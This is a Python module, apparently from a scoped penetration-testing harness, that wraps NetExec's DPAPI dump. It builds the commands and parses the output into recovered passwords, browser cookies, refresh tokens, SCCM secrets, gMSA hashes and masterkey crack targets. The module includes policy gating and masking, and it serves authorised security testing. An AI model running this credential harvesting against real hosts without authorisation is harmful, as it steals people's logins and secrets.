"""Typed wrapper around NetExec's DPAPI extraction on the smb protocol.

DPAPI (the Data Protection API) is where Windows keeps a user's and the machine's protected secrets:
Credential Manager entries, saved RDP/scheduled-task/IIS credentials, browser logins and cookies,
Wi-Fi keys, and the masterkeys that unlock them (MITRE ATT&CK T1555 / T1552). With local-admin on a
host, NetExec can collect and decrypt those secrets, or dump the masterkey hashes for offline
cracking. This is a privileged, state-touching dump (it uses remote registry / remote ops), so it is
classified intrusive -- gated like DCSync and the other credential dumps.

Two capabilities, both verified against the installed NetExec (container turboharness-runner-1):
  secrets         `nxc smb <host> -u <user> <secret> (-d <domain> | --local-auth) --dpapi [cookies] [nosystem]`
                  decrypts DPAPI secrets the account can reach. `cookies` also dumps browser cookies;
                  `nosystem` skips the SYSTEM (machine) DPAPI store.
  masterkey_hash  `... -M dpapi_hash`
                  dumps the user DPAPI masterkey hashes (`$DPAPImk$...`) for offline cracking.

Like the other tool modules this is DATA: the request model is the allowlist, every field is
explicit, and the runner execs the argument vector with no shell. The authenticating login (any
local-admin-capable account) is revealed at run time, masked in every logged command, and passed
verbatim only to exec. Everything DPAPI returns is a SECRET: the parser returns structured results
for the depot path, and the tool layer never logs them.

VERIFIED (nxc smb --help + source under /opt/nxc/.../nxc):
  flags       `--dpapi [{nosystem,cookies} ...]`, `-M dpapi_hash`, auth `-u / -p / -H / --aesKey /
              (-d | --local-auth)` (nxc smb --help).
  output      every console line is "<col1> <host> <port> <hostname> <message>"; the parser searches
              the message substring (like gpp.py), matching the module's own lines:
                credential      "[<winuser>][<TAG>] <target> - <username>:<password>"  (helpers/dpapi.py:215)
                system key      "dpapi_machinekey:<hex>" / "dpapi_userkey:<hex>"        (protocols/smb.py:2399)
                gMSA            "GMSA ID: <id>   NTLM: <32-hex>"                         (protocols/smb.py:2411)
                masterkey hash  "<user>:$DPAPImk$<version>*<context>*<sid>*..."         (dploot masterkey.py:56)
  Validate the parsers against a live run on a lab host before the result is trusted.
"""

from __future__ import annotations

import ipaddress
import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, field_validator, model_validator
from .logins import sam

from ..policy.scope import ActionClass

# A privileged DPAPI dump (remote registry / remote ops), not a plain read -- same class as DCSync.
ACTION_CLASS = ActionClass.intrusive

MAX_ROWS = 10000

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only, never the secret
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"
_STARS = "********"

# Every secret line nxc prints about DPAPI loot has one of these shapes (nxc/helpers/dpapi.py):
#   [winuser][TAG] <target> - <account>:<secret>      CREDENTIAL (Credential Manager), IEX (vaults),
#                                                    a browser's saved logins (CHROME, FIREFOX, ...)
#                                                    and cookies
#   [winuser][BROWSER] Google Refresh Token: <service>:<token>
#   [TAG] <account>:<secret>  |  [TAG] <secret>  |  [TAG] <variable>:<value>
#                                                    SCCM: "NAA Account" / "Task sequences secret" /
#                                                    "Collection Variable"
# A missing target is written as a lone `-`; the vault and browser writers add another ` - ` to a
# target that already ends in one. Tags are not fixed: a browser's name is whatever dploot reports.
_TAGGED = re.compile(r"\[(?P<winuser>[^\]]*)\]\[(?P<tag>[^\]]+)\]\s+(?P<rest>\S.*)$")
_SCCM_LINE = re.compile(r"\[(?P<tag>[^\]]+)\]\s+(?P<rest>\S.*)$")
_REFRESH = "Google Refresh Token: "
_NOT_A_BROWSER = {"CREDENTIAL", "IEX"}
# what follows the tag of an SCCM line: an account and its password, a bare secret, or a variable
_SCCM = {"NAA Account": "credential", "Task sequences secret": "secret", "Collection Variable": "variable"}
# SYSTEM DPAPI keys
_SYSKEY = re.compile(r"dpapi_(?P<which>machinekey|userkey):(?P<key>[0-9a-fA-F]+)")
# gMSA managed password recovered as an NT hash
_GMSA = re.compile(r"GMSA ID:\s*(?P<id>\S+)\s+NTLM:\s*(?P<nt>[0-9a-fA-F]{32})")
# a user DPAPI masterkey hash for offline cracking
_MKHASH = re.compile(r"(?P<account>[^\s:]+):(?P<hash>\$DPAPImk\$\S+)")


class Mode(str, Enum):
    """The fixed allowlist of DPAPI capabilities this tool will run."""

    secrets = "secrets"              # --dpapi: decrypt DPAPI secrets the account can reach
    masterkey_hash = "masterkey_hash"  # -M dpapi_hash: dump masterkey hashes for offline cracking


class DpapiRequest(BaseModel):
    """A runnable DPAPI dump: the target host, the login, exactly one secret, the mode and (for the
    secrets mode) whether to include cookies and whether to skip the SYSTEM store."""

    model_config = ConfigDict(extra="forbid")

    host: str                  # the target host (nxc target); the plan's policy target
    username: str
    domain: str | None = None  # the AD domain; omitted (with local_auth) for a local-SAM login
    local_auth: bool = False   # authenticate locally to the host (SAM), not to the domain
    mode: Mode = Mode.secrets
    cookies: bool = False       # secrets mode: also dump browser cookies
    nosystem: bool = False      # secrets mode: skip the SYSTEM (machine) DPAPI store
    # exactly one secret (the login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None

    @field_validator("host")
    @classmethod
    def _host(cls, value: str) -> str:
        value = value.strip()
        try:
            ipaddress.ip_address(value)
        except ValueError:
            raise ValueError("host must be an IP address so egress can be checked")
        return value

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().rstrip(".").lower()
        if not value:
            return None
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if _CONTROL.search(value) or not value:
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> DpapiRequest:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        if not self.local_auth and not self.domain:
            raise ValueError("give a domain, or set local_auth for a local-SAM login")
        if (self.cookies or self.nosystem) and self.mode is not Mode.secrets:
            raise ValueError("cookies/nosystem only apply to the secrets mode")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"

    def _login(self) -> str:
        return sam(self.username)


class DpapiSpec(BaseModel):
    """The persistable part: everything but the secret. The plan stores this and names a depot item
    (credential_id); the engine reveals the login at run time and calls to_request()."""

    model_config = ConfigDict(extra="forbid")

    host: str
    username: str
    domain: str | None = None
    local_auth: bool = False
    mode: Mode = Mode.secrets
    cookies: bool = False
    nosystem: bool = False
    credential_id: str

    _host = field_validator("host")(DpapiRequest._host.__func__)
    _domain = field_validator("domain")(DpapiRequest._domain.__func__)
    _username = field_validator("username")(DpapiRequest._username.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> DpapiRequest:
        return DpapiRequest(
            host=self.host, username=self.username, domain=self.domain, local_auth=self.local_auth,
            mode=self.mode, cookies=self.cookies, nosystem=self.nosystem, **secret,
        )


def build_argv(req: DpapiRequest, *, mask: bool = False) -> list[str]:
    """The exact argument vector for one DPAPI dump. mask=True stars the login secret. The runner
    passes this to exec (no shell). No recovered value ever appears here."""
    argv = ["nxc", "smb", req.host, "-u", req._login()]
    if req.password is not None:
        argv += ["-p", _STARS if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-H", _STARS if mask else req._hashes()]
    else:  # aes_key
        argv += ["--aesKey", _STARS if mask else req.aes_key]
    if req.local_auth:
        argv += ["--local-auth"]
    else:
        argv += ["-d", req.domain]
    if req.mode is Mode.secrets:
        dpapi = ["--dpapi"]
        if req.cookies:
            dpapi.append("cookies")
        if req.nosystem:
            dpapi.append("nosystem")
        argv += dpapi
    else:  # masterkey_hash
        argv += ["-M", "dpapi_hash"]

    exempt = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, _STARS,
              req._login(), req.domain}
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: DpapiRequest) -> str:
    """The masked command line for the operator to run by hand."""
    return " ".join(build_argv(req, mask=True))


def _target_and_login(rest: str) -> tuple[str, str]:
    """Split `<target> - <account>:<secret>` -- also `<target> <account>:<secret>`, and a missing
    target written as a leading `-` -- into the target and the `<account>:<secret>` part. On the
    FIRST ` - `, so that a secret containing one stays whole."""
    if " - " in rest:
        target, login = rest.split(" - ", 1)
        if login.startswith("- "):  # `<target> - - <login>`: the vault shape
            login = login[2:]
    elif " " in rest:
        target, login = rest.split(" ", 1)
    else:
        target, login = "", rest
    return target.strip().strip("-").strip(), login


def parse_dpapi(stdout: str) -> list[dict]:
    """Structured DPAPI results, every one a SECRET for the depot path (never logged):
      {kind:"credential",      winuser, tag, target, account, secret}  -- a recovered login
      {kind:"cookie",          winuser, tag, target, account, secret}  -- a browser cookie: name, value
      {kind:"token",           winuser, tag, service, token}           -- a Google refresh token
      {kind:"secret",          tag, secret}                            -- an SCCM task-sequence secret
      {kind:"variable",        tag, name, value}                       -- an SCCM collection variable
      {kind:"masterkey_hash",  account, hash}                          -- a $DPAPImk$ crack target
      {kind:"gmsa_nt",         account, nt_hash}                       -- a gMSA managed password (NT)
      {kind:"dpapi_systemkey", which, key}                             -- the SYSTEM machine/user key
    Each nxc console line is searched for its message (the 4-column prefix is ignored)."""
    out: list[dict] = []
    for raw in stdout.splitlines():
        if len(out) >= MAX_ROWS:
            break
        line = raw.rstrip()
        m = _MKHASH.search(line)
        if m:
            out.append({"kind": "masterkey_hash", "account": m.group("account"), "hash": m.group("hash")})
            continue
        m = _TAGGED.search(line)
        if m:
            tag, winuser, rest = m.group("tag"), m.group("winuser"), m.group("rest")
            if rest.startswith(_REFRESH) and tag not in _NOT_A_BROWSER:
                service, _, token = rest[len(_REFRESH):].partition(":")
                if token:
                    out.append({"kind": "token", "winuser": winuser, "tag": tag,
                                "service": service, "token": token})
                continue
            target, login = _target_and_login(rest)
            account, separator, secret = login.partition(":")
            if not separator:
                continue
            # A browser's saved login has a URL for its target (or none); a cookie has host and path.
            cookie = tag not in _NOT_A_BROWSER and target != "" and "://" not in target
            out.append({"kind": "cookie" if cookie else "credential", "winuser": winuser, "tag": tag,
                        "target": target, "account": account, "secret": secret})
            continue
        m = _SCCM_LINE.search(line)
        if m and m.group("tag") in _SCCM:  # only these: nxc's own "[+] host\\user:password" login
            # line has a single bracket group too, and the login we typed is not recovered loot
            kind, rest = _SCCM[m.group("tag")], m.group("rest")
            if kind == "secret":
                out.append({"kind": "secret", "tag": m.group("tag"), "secret": rest})
            else:
                name, separator, value = rest.partition(":")
                if separator and value:
                    out.append({"kind": kind, "tag": m.group("tag"),
                                "account" if kind == "credential" else "name": name,
                                "secret" if kind == "credential" else "value": value})
            continue
        m = _GMSA.search(line)
        if m:
            out.append({"kind": "gmsa_nt", "account": m.group("id"), "nt_hash": m.group("nt").lower()})
            continue
        m = _SYSKEY.search(line)
        if m:
            out.append({"kind": "dpapi_systemkey", "which": m.group("which"), "key": m.group("key").lower()})
    return out
